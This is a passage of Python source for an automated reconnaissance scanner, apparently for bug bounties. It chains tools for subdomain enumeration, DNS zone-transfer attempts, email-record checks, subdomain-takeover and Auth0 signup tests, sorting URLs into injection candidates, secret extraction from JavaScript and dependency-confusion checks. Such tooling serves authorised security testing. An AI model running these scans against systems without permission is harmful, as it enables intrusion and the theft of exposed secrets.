import argparse
import base64
import concurrent.futures
import json
import os
import re
import subprocess
import shutil
import tempfile
import threading
from datetime import datetime as date
import logging
import logging_config  # noqa: F401  (configures the "Falcon" logger on import)
import requests
from urllib.parse import parse_qs, quote, urlencode, urlparse, urlunparse
import urllib3
from requests.adapters import HTTPAdapter
from urllib3.util.retry import Retry
from tqdm import tqdm
import dns.exception
import dns.query
import dns.resolver
import dns.zone
import yaml

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

logger = logging.getLogger("Falcon")


def find_go_bin(name: str) -> str:
    """Return the full path to a Go tool, preferring ~/go/bin over anything
    else in PATH. This avoids picking up Python shims (e.g. httpx from pip)
    that shadow the real projectdiscovery binaries."""
    ext = ".exe" if os.name == "nt" else ""
    candidate = os.path.join(os.path.expanduser("~/go/bin"), name + ext)
    if os.path.isfile(candidate):
        return candidate
    return name  # fall back to whatever is first in PATH


class Colors:
    """Class to define ANSI color codes for terminal output"""

    def __init__(self):
        """Initialize color codes"""
        self.GREEN = "\033[32m"
        self.RED = "\033[31m"
        self.BLUE = "\033[34m"
        self.SKY_BLUE = "\033[38;5;153m"
        self.END = "\033[0m"


color = Colors()

# Banner for the script, displayed at the start
banner = rf"""{color.GREEN}
    ______      __                      __  __            __
   / ____/___ _/ /________  ____  ___  / / / /_  ______  / /____  _____
  / /_  / __ `/ / ___/ __ \/ __ \/ _ \/ /_/ / / / / __ \/ __/ _ \/ ___/
 / __/ / /_/ / / /__/ /_/ / / / /  __/ __  / /_/ / / / / /_/  __/ /
/_/    \__,_/_/\___/\____/_/ /_/\___/_/ /_/\__,_/_/ /_/\__/\___/_/
                                                            Coder: OctaYus0x01
                                                            https://github.com/octayus
                                                                                            {color.END}
"""

def tool_path(name):
    """Resolved path of an installed tool, or None."""
    p = find_go_bin(name)
    if os.path.isabs(p):
        return p if os.path.isfile(p) else None
    return shutil.which(p)


def has_data(path):
    return bool(path) and os.path.isfile(path) and os.path.getsize(path) > 0


def read_lines(path):
    with open(path, "r", encoding="utf-8", errors="replace") as f:
        return [line.strip() for line in f if line.strip()]


def count_lines(path):
    try:
        with open(path, "r", encoding="utf-8", errors="replace") as f:
            return sum(1 for line in f if line.strip())
    except OSError:
        return 0


def normalize_domains(lines):
    """Bare, unique hostnames from user input (tolerates URLs, ports, wildcards, comments)."""
    seen, out = set(), []
    for line in lines:
        parts = line.strip().split()
        if not parts or parts[0].startswith("#"):
            continue
        tok = parts[0]
        host = (urlparse(tok).netloc or tok).split("/")[0].split(":")[0].lower().lstrip("*.")
        if host and host not in seen:
            seen.add(host)
            out.append(host)
    return out


def run_tool(name, args, *, log_dir=None, timeout=None, stdin=None, input=None,
             stdout="log", cwd=None, env=None):
    """Run an external tool; returns the CompletedProcess, or None when the tool
    is missing or timed out (both are logged here).

    stdout: "log"     -> appended to <log_dir>/<name>.log with stderr
            "stream"  -> inherit the terminal (live progress)
            "capture" -> returned in .stdout (only for small outputs)
            <path>    -> written straight to that file, never held in RAM
    stdin:  path of a file to feed on stdin (default: /dev/null, so tools that
            auto-read a piped stdin never block).
    """
    exe = tool_path(name)
    if not exe:
        logger.warning(f"{color.RED}(-) {name} not found in PATH, skipping{color.END}")
        return None
    files = []
    try:
        log_f = None
        if log_dir and stdout != "stream":
            os.makedirs(log_dir, exist_ok=True)
            log_f = open(os.path.join(log_dir, f"{name}.log"), "ab")
            files.append(log_f)
        if stdout == "stream":
            out = None
        elif stdout == "capture":
            out = subprocess.PIPE
        elif stdout == "log":
            out = log_f or subprocess.DEVNULL
        else:
            out = open(stdout, "wb")
            files.append(out)
        kwargs = {
            "stdout": out,
            "stderr": None if stdout == "stream" else (log_f or subprocess.DEVNULL),
            "cwd": cwd,
            "env": env,
            "timeout": timeout,
        }
        if input is not None:
            kwargs["input"] = input
        elif stdin:
            in_f = open(stdin, "rb")
            files.append(in_f)
            kwargs["stdin"] = in_f
        else:
            kwargs["stdin"] = subprocess.DEVNULL
        return subprocess.run([exe, *args], **kwargs)
    except subprocess.TimeoutExpired:
        logger.warning(f"{color.RED}(-) {name} timed out after {timeout}s{color.END}")
        return None
    finally:
        for f in files:
            f.close()


class Module:
    """Base for scan modules: output-dir paths and tool runs logged to <output>/logs/."""

    def __init__(self, output_file):
        self.output_file = output_file

    def path(self, *parts):
        return os.path.join(self.output_file, *parts)

    def run(self, name, args, **kwargs):
        return run_tool(name, args, log_dir=self.path("logs"), **kwargs)

    @staticmethod
    def require(name):
        if tool_path(name):
            return True
        logger.warning(f"{color.RED}(-) {name} not found in PATH, skipping{color.END}")
        return False

    def need_input(self, path, what):
        if has_data(path):
            return True
        logger.warning(f"{color.RED}(-) {os.path.basename(path)} missing or empty, skipping {what}{color.END}")
        return False

    def ffuf_host(self, host, wordlist, match_codes, extra=(), timeout=1800):
        """Fuzz <host>/FUZZ with ffuf and return its result dicts."""
        fd, tmp = tempfile.mkstemp(suffix=".json")
        os.close(fd)
        try:
            self.run("ffuf", ["-u", host.rstrip("/") + "/FUZZ", "-w", wordlist,
                              "-mc", match_codes, "-o", tmp, "-of", "json", "-s", *extra],
                     timeout=timeout)
            if not has_data(tmp):
                return []
            with open(tmp, "r", encoding="utf-8", errors="replace") as f:
                return json.load(f).get("results", [])
        except json.JSONDecodeError:
            return []
        finally:
            os.unlink(tmp)


def _separator():
    logger.info(f"\n{color.SKY_BLUE}{'=' * 40}{color.END}\n")


class MakeDirectories(Module):
    """Create the output directory layout."""

    LAYOUT = {
        "hosts": ["alive-hosts.txt", "httpx.txt", "subs.txt", "https-alive.txt",
                  "cnames.txt", "zone-transfer.txt"],
        "urls": ["all-urls.txt", "js-files.txt", "leaked-docs.txt", "mantra_output.txt",
                 "jsluice-secrets.txt", "jsluice-urls.txt", "params.txt",
                 "gf-xss.txt", "gf-ssrf.txt", "gf-lfi.txt", "gf-ssti.txt",
                 "gf-sqli.txt", "gf-redirect.txt"],
        "vuln": ["nuclei-output.txt", "nuclei-dast-output.txt", "ffuf-output.txt",
                 "missing-dmarc.json", "takeovers.json", "aws_vuln_bucket.txt",
                 "lfi-urls.txt", "lfi-subs.txt", "cors.txt", "crlf.txt", "403-bypass.txt",
                 "api-endpoints.txt", "dirsearch-output.txt", "dalfox-xss.txt",
                 "open-redirects.txt", "secrets.txt", "trufflehog.txt", "waf.txt",
                 "params-arjun.txt"],
        "screenshots": [],
    }

    def mk_dirs(self):
        for d, files in self.LAYOUT.items():
            os.makedirs(self.path(d), exist_ok=True)
            for f in files:
                # Append mode creates missing files without truncating earlier results.
                open(self.path(d, f), "a").close()
            logger.info(f"{color.GREEN}[+] {d}/ ready{color.END}")
        _separator()


class SubdomainsCollector(Module):
    """Collect and probe subdomains"""

    def __init__(self, domains, output_file):
        super().__init__(output_file)
        self.domains = domains

    def subfinder_subs(self):
        """subfinder + amass (passive) to enumerate, dnsx to keep only resolving names"""
        output = self.path("hosts", "subs.txt")
        all_subs = self.path("hosts", "subs-all.txt")
        if os.path.isfile(all_subs):
            os.unlink(all_subs)

        logger.info(f"{color.GREEN}(+) Subdomain enumeration (subfinder){color.END}")
        self.run("subfinder", ["-dL", self.domains, "-all", "-o", output], stdout="stream")

        if tool_path("amass"):
            logger.info(f"{color.GREEN}(+) Subdomain enumeration (amass passive){color.END}")
            fd, amass_tmp = tempfile.mkstemp(suffix=".txt")
            os.close(fd)
            try:
                self.run("amass", ["enum", "-passive", "-nocolor", "-df", self.domains,
                                   "-o", amass_tmp], timeout=600)
                if has_data(amass_tmp):
                    self.run("anew", ["-q", output], stdin=amass_tmp, timeout=60)
            finally:
                os.unlink(amass_tmp)

        if tool_path("dnsx") and has_data(output):
            logger.info(f"{color.GREEN}(+) DNS resolution with dnsx{color.END}")
            resolved = self.path("hosts", "subs-resolved.txt")
            self.run("dnsx", ["-l", output, "-o", resolved, "-silent"], timeout=600)
            if has_data(resolved):
                # Keep the unfiltered list: dangling CNAMEs don't resolve, so dnsx
                # drops exactly the subdomains the takeover checks need.
                shutil.copy2(output, all_subs)
                shutil.copy2(resolved, output)
                logger.info(f"{color.GREEN}(+) dnsx resolved subs saved to {output}{color.END}")

    def probe(self):
        """Probe subdomains with httpx; append new live URLs to alive-hosts.txt"""
        subs = self.path("hosts", "subs.txt")
        httpx_out = self.path("hosts", "httpx.txt")
        alive = self.path("hosts", "alive-hosts.txt")
        if not self.need_input(subs, "probing"):
            return
        logger.info(f"{color.GREEN}(+) Probing alive hosts{color.END}")
        p = self.run("httpx", ["-list", subs, "-sc", "-title", "-fr", "-tech-detect", "-ip",
                               "-cname", "-cdn", "-favicon", "-o", httpx_out], stdout="stream")
        if p is None or not has_data(httpx_out):
            return

        hosts = read_lines(alive) if os.path.isfile(alive) else []
        known = set(hosts)
        new = []
        for line in read_lines(httpx_out):
            url = line.split()[0]
            if url.startswith("http") and url not in known:
                known.add(url)
                new.append(url)
        if new:
            with open(alive, "a", encoding="utf-8") as f:
                f.write("\n".join(new) + "\n")
        https = [h for h in hosts + new if h.startswith("https://")]
        if https:
            with open(self.path("hosts", "https-alive.txt"), "w", encoding="utf-8") as f:
                f.write("\n".join(https) + "\n")


class DmarcFinder(Module):
    """Check SPF/DMARC/DKIM records and DNS zone transfers"""

    _DKIM_SELECTORS = ["default", "google", "mail", "dkim", "selector1", "selector2", "k1", "smtp"]

    def __init__(self, domains, output_file):
        super().__init__(output_file)
        self.domains = domains

    @staticmethod
    def _txt_records(name, timeout=3, lifetime=6):
        resolver = dns.resolver.Resolver()
        resolver.timeout = timeout
        resolver.lifetime = lifetime
        try:
            answers = resolver.resolve(name, "TXT")
        except dns.exception.DNSException:
            return []
        # A TXT record may be split into several quoted strings; join them.
        return [b"".join(r.strings).decode("utf-8", errors="replace") for r in answers]

    def check_spf(self, domain):
        return any(t.lower().startswith("v=spf1") for t in self._txt_records(domain))

    def check_dmarc(self, domain):
        """Return the DMARC policy (none/quarantine/reject), or None if there is no record."""
        for t in self._txt_records(f"_dmarc.{domain}"):
            if t.lower().startswith("v=dmarc1"):
                m = re.search(r"(?:^|;)\s*p\s*=\s*(\w+)", t, re.IGNORECASE)
                return m.group(1).lower() if m else "none"
        return None

    def check_dkim(self, domain):
        """Return the first common selector with a DKIM record, or None."""
        for sel in self._DKIM_SELECTORS:
            if any("v=DKIM1" in t for t in self._txt_records(f"{sel}._domainkey.{domain}", 2, 4)):
                return sel
        return None

    def check_zone_transfer(self):
        """Attempt DNS zone transfer (AXFR) against every nameserver of each target domain."""
        output = self.path("hosts", "zone-transfer.txt")
        findings = []
        logger.info(f"{color.GREEN}(+) Testing DNS zone transfer (AXFR){color.END}")
        for domain in read_lines(self.domains):
            try:
                ns_answers = dns.resolver.resolve(domain, "NS")
            except dns.exception.DNSException:
                continue
            for ns in ns_answers:
                ns_host = str(ns.target).rstrip(".")
                # dns.query.xfr() needs an IP address, not a hostname.
                try:
                    ns_ips = [r.to_text() for r in dns.resolver.resolve(ns_host, "A")]
                except dns.exception.DNSException:
                    continue
                for ns_ip in ns_ips:
                    try:
                        zone = dns.zone.from_xfr(dns.query.xfr(ns_ip, domain, timeout=5, lifetime=20))
                    except Exception:
                        continue
                    msg = (f"[!] ZONE TRANSFER ALLOWED: {domain} via {ns_host} "
                           f"({ns_ip}, {len(zone.nodes)} records)")
                    findings.append(msg)
                    logger.warning(f"{color.RED}{msg}{color.END}")
                    break
        with open(output, "w", encoding="utf-8") as f:
            f.write("\n".join(findings) + "\n" if findings else "")
        if findings:
            logger.warning(f"{color.RED}[!] {len(findings)} zone transfer(s) possible → {output}{color.END}")
        else:
            logger.info(f"{color.GREEN}(+) No zone transfers allowed{color.END}")

    def validate_domains(self):
        """Check SPF, DMARC and DKIM for every input domain"""
        logger.info(f"{color.GREEN}(+) Checking for DMARC, SPF, DKIM records{color.END}")
        results = []
        for domain in tqdm(read_lines(self.domains), desc="Checking DMARC/SPF/DKIM"):
            spf = self.check_spf(domain)
            policy = self.check_dmarc(domain)
            dkim_sel = self.check_dkim(domain)
            # p=none only monitors; spoofed mail is still delivered. DKIM selectors
            # can't be enumerated, so a miss on common guesses isn't counted.
            dmarc_ok = policy in ("quarantine", "reject")
            results.append({
                "domain":        domain,
                "spf_valid":     spf,
                "dmarc_valid":   dmarc_ok,
                "dmarc_policy":  policy,
                "dkim_valid":    dkim_sel is not None,
                "dkim_selector": dkim_sel,
                "status":        "Valid" if spf and dmarc_ok else "Vulnerable",
            })
            issues = []
            if not spf:
                issues.append("SPF missing")
            if policy is None:
                issues.append("DMARC missing")
            elif not dmarc_ok:
                issues.append(f"DMARC p={policy}")
            if not dkim_sel:
                issues.append("DKIM not found on common selectors")
            if issues:
                logger.info(f"{color.RED}(-) {domain}: {', '.join(issues)}{color.END}")

        output_json = self.path("vuln", "missing-dmarc.json")
        with open(output_json, "w", encoding="utf-8") as f:
            json.dump(results, f, indent=4)
        vulnerable = sum(1 for r in results if r["status"] == "Vulnerable")
        logger.info(
            f"{color.GREEN}[+] Email security check done — {vulnerable}/{len(results)} "
            f"domain(s) vulnerable → {output_json}{color.END}")
        _separator()


class SubdomainTakeOver(Module):
    """Check for potential subdomain takeovers"""

    _NUCLEI_LINE = re.compile(r"\[([^\]]+)\]\s+\[[^\]]+\]\s+\[[^\]]+\]\s+(\S+)")

    def __init__(self, domains, output_file, auth0_email=""):
        super().__init__(output_file)
        self.domains = domains
        self.auth0_email = auth0_email

    def _subs_input(self):
        all_subs = self.path("hosts", "subs-all.txt")
        return all_subs if has_data(all_subs) else self.path("hosts", "subs.txt")

    def get_cname(self):
        """Get CNAME records for all subdomains"""
        subs = self._subs_input()
        output = self.path("hosts", "cnames.txt")
        if not self.need_input(subs, "CNAME analysis"):
            return
        logger.info(f"{color.GREEN}(+) CNAME analysis for possible takeovers{color.END}")
        self.run("cnfinder", ["-l", subs, "-o", output], timeout=300)
        if has_data(output):
            logger.info(f"{color.GREEN}(+) Found total of: {count_lines(output)} CNAME. {color.END}")

    def test_takeover(self):
        """Test for subdomain takeovers with nuclei's takeover templates"""
        subs = self._subs_input()
        nuclei_out = self.path("vuln", "takeovers-nuclei.txt")
        takeovers_json = self.path("vuln", "takeovers.json")
        if not has_data(subs):
            logger.debug("No subdomains file for takeover tests, skipping")
            return
        if os.path.isfile(nuclei_out):
            os.unlink(nuclei_out)
        logger.info(f"{color.GREEN}(+) Running nuclei takeover templates{color.END}")
        self.run("nuclei", ["-l", os.path.abspath(subs), "-t", "http/takeovers/",
                            "-silent", "-nc", "-o", nuclei_out], timeout=900)

        takeovers = []
        if os.path.isfile(nuclei_out):
            for line in read_lines(nuclei_out):
                m = self._NUCLEI_LINE.match(line)
                service, subdomain = (m.group(1), m.group(2)) if m else ("unknown", line)
                takeovers.append({"subdomain": subdomain, "service": service, "tool": "nuclei"})
                logger.info(f"{color.RED}[!] Takeover: {subdomain} ({service}) via nuclei{color.END}")

        with open(takeovers_json, "w", encoding="utf-8") as f:
            json.dump(takeovers, f, indent=4)
        if takeovers:
            logger.info(f"{color.RED}[!] {len(takeovers)} subdomain takeover(s) found → {takeovers_json}{color.END}")
        else:
            logger.info(f"{color.GREEN}(+) No subdomain takeovers found{color.END}")

    def auth0(self):
        """Test for Auth0 unauthenticated account creation (BadAuth0)"""
        if not self.auth0_email:
            return
        alive = self.path("hosts", "alive-hosts.txt")
        if not self.need_input(alive, "Auth0 test"):
            return
        output_dir = self.path("hosts", "auth0")
        os.makedirs(output_dir, exist_ok=True)
        logger.info(f"{color.GREEN}(+) Testing for Auth0 self account signup{color.END}")
        if self.run("BadAuth0", ["-l", alive, "-o", output_dir + "/", "-e", self.auth0_email],
                    stdout="stream") is not None:
            logger.info(f"{color.GREEN}(+) BadAuth0 scan completed → {output_dir}{color.END}")


class BucketFinder(Module):
    """Find S3 buckets behind CNAMEs and in collected URLs"""

    def __init__(self, domains, output_file):
        super().__init__(output_file)
        self.domains = domains

    def buckets_cli(self):
        """Extract AWS S3 CNAMEs and test them with s3scanner if installed"""
        cnames = self.path("hosts", "cnames.txt")
        aws_cnames = self.path("hosts", "aws_cnames.txt")
        if not has_data(cnames):
            logger.info(f"{color.SKY_BLUE}(-) No CNAME records found, skipping CNAME-based bucket check{color.END}")
            return
        buckets = []
        for line in read_lines(cnames):
            parts = line.split()
            if len(parts) >= 3 and "s3" in parts[2] and "amazonaws" in parts[2]:
                buckets.append(parts[2].strip("."))
        if not buckets:
            logger.info(f"{color.SKY_BLUE}No AWS CNAMEs found in CNAME list.{color.END}")
            return
        with open(aws_cnames, "w", encoding="utf-8") as f:
            f.write("\n".join(buckets) + "\n")
        logger.info(f"{color.SKY_BLUE}{len(buckets)} AWS CNAME(s) written to {aws_cnames}{color.END}")
        if tool_path("s3scanner"):
            self.run("s3scanner", ["scan", "-l", aws_cnames, "-o", self.path("vuln", "aws_vuln_bucket.txt")],
                     timeout=900)
            logger.info(f"{color.GREEN}(+) s3scanner bucket check completed{color.END}")
        else:
            logger.info(f"{color.SKY_BLUE}Install s3scanner to test those buckets' permissions.{color.END}")

    def aws_extractor(self):
        urls = self.path("urls", "all-urls.txt")
        if not self.need_input(urls, "aws_extractor"):
            return
        logger.info(f"{color.GREEN}(+) Running aws_extractor (50 workers){color.END}")
        self.run("aws_extractor", ["-u", urls, "-test-takeover", "-w", "50",
                                   "-o", self.path("vuln", "aws-extractor.txt")])


class WafDetector(Module):
    """Detect WAFs on alive hosts with wafw00f"""

    def detect(self):
        hosts = self.path("hosts", "alive-hosts.txt")
        output = self.path("vuln", "waf.txt")
        if not self.need_input(hosts, "WAF detection"):
            return
        logger.info(f"{color.GREEN}(+) Detecting WAFs with wafw00f{color.END}")
        self.run("wafw00f", ["-i", hosts, "-o", output, "-f", "txt"], timeout=600)
        if has_data(output):
            logger.info(f"{color.GREEN}(+) WAF detection done — {count_lines(output)} result(s) → {output}{color.END}")
        else:
            logger.info(f"{color.SKY_BLUE}(-) No WAFs detected{color.END}")


class ScreenshotCapture(Module):
    """Screenshot alive hosts with gowitness"""

    def capture(self):
        hosts = self.path("hosts", "alive-hosts.txt")
        shots = self.path("screenshots")
        if not self.need_input(hosts, "screenshots"):
            return
        os.makedirs(shots, exist_ok=True)
        logger.info(f"{color.GREEN}(+) Capturing screenshots with gowitness{color.END}")
        self.run("gowitness", ["scan", "file", "-f", hosts, "--screenshot-path", shots], timeout=900)
        n = sum(1 for f in os.listdir(shots) if f.lower().endswith((".png", ".jpg", ".jpeg")))
        logger.info(f"{color.GREEN}(+) {n} screenshot(s) saved → {shots}{color.END}")


class ParameterDiscovery(Module):
    """Discover hidden GET/POST parameters with arjun"""

    def discover(self):
        hosts = self.path("hosts", "alive-hosts.txt")
        output = self.path("vuln", "params-arjun.txt")
        if not self.need_input(hosts, "parameter discovery"):
            return
        logger.info(f"{color.GREEN}(+) Discovering hidden parameters with arjun{color.END}")
        self.run("arjun", ["-i", hosts, "-oT", output, "--stable"], timeout=1200)
        if has_data(output):
            logger.info(f"{color.GREEN}(+) Found {count_lines(output)} parameter(s) → {output}{color.END}")
        else:
            logger.info(f"{color.SKY_BLUE}(-) No hidden parameters found{color.END}")


class UrlFinder(Module):
    """Collect URLs and extract JS files, documents, secrets and dependency-confusion candidates"""

    GF_PATTERNS = ["xss", "ssrf", "lfi", "sqli", "ssti", "redirect"]

    def __init__(self, domains, output_file):
        super().__init__(output_file)
        self.domains = domains
        self.urls_dir = self.path("urls")
        self.alive = self.path("hosts", "alive-hosts.txt")
        self.all_urls = self.path("urls", "all-urls.txt")
        self.params_out = self.path("urls", "params.txt")
        self.js_output = self.path("urls", "js-files.txt")
        self.leaked_docs = self.path("urls", "leaked-docs.txt")
        self.mantra_output = self.path("urls", "mantra_output.txt")
        self.jsluice_secrets = self.path("urls", "jsluice-secrets.txt")
        self.jsluice_urls = self.path("urls", "jsluice-urls.txt")

    # -- URL collection -------------------------------------------------
    def _passive_domains_file(self):
        """Temp file of input domains (+ apex for www.*) for archive tools.
        waybackurls, gau --subs and waymore all return subdomains already, so
        querying every alive host again only repeats the same lookups."""
        domains = []
        for d in read_lines(self.domains):
            domains.append(d)
            if d.startswith("www."):
                domains.append(d[4:])
        fd, path = tempfile.mkstemp(suffix=".txt")
        with os.fdopen(fd, "w", encoding="utf-8") as f:
            f.write("\n".join(dict.fromkeys(domains)) + "\n")
        return path

    @staticmethod
    def _ensure_gau_config():
        """gau complains on every run without ~/.gau.toml; write a sane default."""
        cfg = os.path.expanduser("~/.gau.toml")
        if os.path.isfile(cfg):
            return
        try:
            with open(cfg, "w", encoding="utf-8") as f:
                f.write(
                    'threads = 5\n'
                    'verbose = false\n'
                    'retries = 3\n'
                    'providers = ["wayback","commoncrawl","otx","urlscan"]\n'
                    'blacklist = ["ttf","woff","svg","png","jpg","gif"]\n\n'
                    '[urlscan]\n  apikey = ""\n\n'
                    '[filters]\n  from = ""\n  to = ""\n'
                )
        except OSError as e:
            logger.debug(f"could not write default gau config: {e}")

    def _archive_tool(self, name, args, domains_file):
        out = os.path.join(self.urls_dir, f".{name}.txt")
        if self.run(name, args, stdin=domains_file, stdout=out) is None:
            return None
        return out

    def _run_waymore(self, domains_file):
        if not tool_path("waymore"):
            return None
        logger.info(f"{color.GREEN}(+) Running waymore for URL collection{color.END}")
        out = os.path.join(self.urls_dir, ".waymore.txt")
        with open(out, "wb") as agg:
            for domain in read_lines(domains_file):
                fd, tmp = tempfile.mkstemp(suffix=".txt")
                os.close(fd)
                try:
                    self.run("waymore", ["-i", domain, "-mode", "U", "-oU", tmp])
                    with open(tmp, "rb") as tf:
                        shutil.copyfileobj(tf, agg, 1024 * 1024)
                finally:
                    os.unlink(tmp)
        return out

    def _run_paramspider(self):
        if not tool_path("paramspider"):
            logger.warning(f"{color.RED}(-) paramspider not found in PATH{color.END}")
            return None
        logger.info(f"{color.GREEN}(+) Running paramspider for parameter discovery{color.END}")
        out = os.path.join(self.urls_dir, ".paramspider.txt")
        tmp_dir = tempfile.mkdtemp()
        try:
            self.run("paramspider", ["-l", os.path.abspath(self.alive)], cwd=tmp_dir)
            results_dir = os.path.join(tmp_dir, "results")
            if not os.path.isdir(results_dir):
                return None
            with open(out, "wb") as agg:
                for fname in sorted(os.listdir(results_dir)):
                    with open(os.path.join(results_dir, fname), "rb") as fh:
                        shutil.copyfileobj(fh, agg, 1024 * 1024)
            return out
        finally:
            shutil.rmtree(tmp_dir, ignore_errors=True)

    def _merge_unique(self, dest, sources):
        """Merge per-tool files into dest with a streaming `sort -u` that spills
        to disk (-T), so multi-GB URL sets never sit in RAM. The per-tool files
        are deleted afterwards."""
        inputs = [s for s in sources if has_data(s)]
        if inputs:
            if has_data(dest):
                inputs.append(dest)
            fd, tmp = tempfile.mkstemp(suffix=".merge", dir=self.urls_dir)
            os.close(fd)
            # LC_ALL=C: byte-wise compare is much faster and never treats two
            # distinct URLs as equal.
            p = self.run("sort", ["-u", "-T", self.urls_dir, *inputs], stdout=tmp,
                         timeout=1800, env={**os.environ, "LC_ALL": "C"})
            if p is not None and p.returncode == 0:
                os.replace(tmp, dest)
            else:
                os.unlink(tmp)
                logger.debug("sort merge failed; falling back to anew")
                for s in inputs:
                    if s != dest:
                        self.run("anew", ["-q", dest], stdin=s, timeout=600)
        for s in sources:
            if s and s != dest and os.path.isfile(s):
                os.unlink(s)

    def collect_urls(self):
        """Crawl with katana, pull archived URLs, merge, then run gf patterns"""
        if not self.need_input(self.alive, "URL collection"):
            return
        url_files, param_files = [], []

        logger.info(f"{color.GREEN}(+) Collecting all URLs (katana){color.END}")
        katana_out = os.path.join(self.urls_dir, ".katana.txt")
        # Depth/concurrency/rate are capped so the crawl converges; no wall-clock timeout.
        if self.run("katana", ["-list", self.alive, "-d", "3", "-jc", "-fx", "-c", "15",
                               "-rl", "150", "-timeout", "10", "-silent", "-o", katana_out]) is not None:
            url_files.append(katana_out)

        logger.info(f"{color.GREEN}(+) Collecting URLs in parallel (waybackurls, gau, waymore, paramspider){color.END}")
        domains_file = self._passive_domains_file()
        try:
            def _gau():
                self._ensure_gau_config()
                return self._archive_tool("gau", ["--subs"], domains_file)

            jobs = {
                "waybackurls": (lambda: self._archive_tool("waybackurls", [], domains_file), url_files),
                "gau":         (_gau, url_files),
                "waymore":     (lambda: self._run_waymore(domains_file), url_files),
                "paramspider": (self._run_paramspider, param_files),
            }
            with concurrent.futures.ThreadPoolExecutor(max_workers=len(jobs)) as ex:
                futures = {ex.submit(fn): (name, dest) for name, (fn, dest) in jobs.items()}
                for fut in concurrent.futures.as_completed(futures):
                    name, dest = futures[fut]
                    try:
                        path = fut.result()
                    except Exception:
                        logger.exception(f"{name} URL collection failed")
                        continue
                    if path:
                        dest.append(path)
        finally:
            os.unlink(domains_file)

        self._merge_unique(self.all_urls, url_files)
        self._merge_unique(self.params_out, param_files)
        logger.info(f"{color.GREEN}(+) {count_lines(self.all_urls)} unique URL(s) → {self.all_urls}{color.END}")

        if has_data(self.all_urls) and self.require("gf"):
            listed = self.run("gf", ["-list"], stdout="capture", timeout=30)
            installed = set(listed.stdout.decode(errors="replace").split()) if listed else set()
            missing = [pat for pat in self.GF_PATTERNS if pat not in installed]
            if missing:
                # Without these, XSS/LFI/redirect testing silently gets no input.
                logger.warning(f"{color.RED}(-) gf patterns missing: {', '.join(missing)} — "
                               f"install them into ~/.gf (install.sh does this){color.END}")
            with concurrent.futures.ThreadPoolExecutor(max_workers=len(self.GF_PATTERNS)) as ex:
                list(ex.map(lambda pat: self.run("gf", [pat], stdin=self.all_urls,
                                                 stdout=self.path("urls", f"gf-{pat}.txt"), timeout=300),
                            self.GF_PATTERNS))

        # lfi-urls.txt = gf-lfi.txt; lfi-subs.txt = their unique scheme://host
        gf_lfi = self.path("urls", "gf-lfi.txt")
        if has_data(gf_lfi):
            shutil.copy2(gf_lfi, self.path("vuln", "lfi-urls.txt"))
            hosts = {}
            for url in read_lines(gf_lfi):
                parsed = urlparse(url)
                hosts.setdefault(f"{parsed.scheme}://{parsed.netloc}" if parsed.netloc else url, None)
            with open(self.path("vuln", "lfi-subs.txt"), "w", encoding="utf-8") as f:
                f.write("\n".join(hosts) + "\n")

    # -- Extraction -----------------------------------------------------
    def _filter_urls_by_regex(self, pattern_re, dest_file):
        """Append unique URLs whose path matches pattern_re to dest_file (query/fragment stripped)."""
        pattern = re.compile(pattern_re, re.IGNORECASE)
        found = set()
        with open(self.all_urls, "r", encoding="utf-8", errors="replace") as f:
            for line in f:
                # Match the path only, so hosts like docs.example.com or query
                # values like ?next=a.pdf don't count.
                base = line.strip().split("#")[0].split("?")[0]
                if base and pattern.search(base):
                    found.add(base)
        if found:
            self.run("anew", ["-q", dest_file], input="".join(f"{u}\n" for u in sorted(found)).encode(),
                     timeout=60)
        return len(found)

    def extract_js_files(self):
        if not self.need_input(self.all_urls, "JS extraction"):
            return
        logger.info(f"{color.GREEN}[+] Extracting JS files...{color.END}")
        n = self._filter_urls_by_regex(r"\.(js|json)$", self.js_output)
        logger.info(f"{color.GREEN}[+] {n} JS file(s) → {self.js_output}{color.END}")

    def extract_documents(self):
        if not self.need_input(self.all_urls, "document extraction"):
            return
        logger.info(f"{color.GREEN}[+] Extracting documents and backup files...{color.END}")
        n = self._filter_urls_by_regex(
            r"\.(xlsx?|xml|json|pdf|sql|docx?|pptx|txt|zip|tar\.gz|tgz|bak|7z|rar)$", self.leaked_docs)
        logger.info(f"{color.GREEN}[+] {n} document(s) → {self.leaked_docs}{color.END}")

    def extract_js_data_with_jsluice(self):
        """Extract secrets and endpoints from JS files with jsluice (default JS scanner;
        AST-based and far lighter than mantra, which is opt-in via --mantra)."""
        if not self.require("jsluice") or not self.need_input(self.js_output, "jsluice"):
            return
        js_urls = read_lines(self.js_output)
        logger.info(f"{color.GREEN}[+] jsluice: scanning {len(js_urls)} JS URL(s) for secrets + endpoints{color.END}")

        def _run_mode(mode):
            lines = []
            batch_size = 60  # bounded argv
            for i in range(0, len(js_urls), batch_size):
                p = self.run("jsluice", [mode, "-c", "10", "-i", *js_urls[i:i + batch_size]],
                             stdout="capture", timeout=300)
                if p and p.stdout:
                    lines.extend(ln for ln in p.stdout.decode(errors="replace").splitlines() if ln.strip())
            return lines

        secret_lines = _run_mode("secrets")
        if secret_lines:
            with open(self.jsluice_secrets, "w", encoding="utf-8") as f:
                f.write("\n".join(secret_lines) + "\n")
            high = 0
            for ln in secret_lines:
                try:
                    obj = json.loads(ln)
                except json.JSONDecodeError:
                    continue
                sev = (obj.get("severity") or "").lower()
                if sev in ("high", "medium"):
                    high += 1
                    logger.info(f"{color.RED}[!] jsluice secret ({sev}): {obj.get('kind', 'secret')}{color.END}")
            logger.info(
                f"{color.RED}[!] jsluice: {len(secret_lines)} secret finding(s) "
                f"({high} medium/high) → {self.jsluice_secrets}{color.END}")
        else:
            logger.info(f"{color.GREEN}(+) jsluice: no secrets found in JS files{color.END}")

        url_lines = _run_mode("urls")
        if url_lines:
            with open(self.jsluice_urls, "w", encoding="utf-8") as f:
                f.write("\n".join(url_lines) + "\n")
            logger.info(f"{color.GREEN}[+] jsluice: {len(url_lines)} endpoint(s) → {self.jsluice_urls}{color.END}")

    def dependency_confusion_depfusion(self):
        """Find claimable npm packages referenced by JS/sourcemaps with depfusion"""
        if not self.require("depfusion") or not self.need_input(self.js_output, "depfusion"):
            return
        out_dir = self.path("urls", "depfusion")
        os.makedirs(out_dir, exist_ok=True)
        logger.info(f"{color.GREEN}(+) Running depfusion (dependency confusion){color.END}")
        self.run("depfusion", ["-f", os.path.abspath(self.js_output), "-o", out_dir,
                               "-workers", "40", "-no-color"], timeout=900)
        claimable = os.path.join(out_dir, "claimable.txt")
        if has_data(claimable):
            logger.info(f"{color.RED}[!] depfusion: {count_lines(claimable)} claimable package(s) → {claimable}{color.END}")
        else:
